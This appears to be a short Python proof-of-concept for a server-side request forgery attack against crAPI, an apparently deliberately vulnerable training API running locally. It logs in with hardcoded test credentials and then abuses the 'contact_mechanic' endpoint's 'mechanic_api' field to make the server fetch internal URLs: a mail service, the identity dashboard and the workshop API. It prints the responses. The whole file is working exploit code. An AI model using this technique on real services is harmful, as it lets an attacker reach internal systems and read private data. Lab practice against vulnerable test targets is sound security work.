import json, urllib.request
BASE = "http://127.0.0.1:8888"
def post(path, body, token=None):
    h = {"Content-Type": "application/json", "Accept": "application/json"}
    if token: h["Authorization"] = "Bearer " + token
    r = urllib.request.Request(BASE + path, data=json.dumps(body).encode(), headers=h, method="POST")
    with urllib.request.urlopen(r, timeout=20) as resp: return resp.status, resp.read().decode()
tok = json.loads(post("/identity/api/auth/login", {"email": "teste@teste.com", "password": "!123Qwerty"})[1])["token"]
for target in ["http://mailhog:8025/api/v2/messages?limit=1", "http://crapi-identity:8080/identity/api/v2/user/dashboard", "http://crapi-web:80/workshop/api/mechanic"]:
    body = {"mechanic_code": "TRAC_JHN", "problem_details": "ssrf", "vin": "38P7L684B48030329", "mechanic_api": target, "repeat_request_if_failed": False, "number_of_repeats": 1}
    s, b = post("/workshop/api/merchant/contact_mechanic", body, tok)
    print(target, "->", s, b[:300])
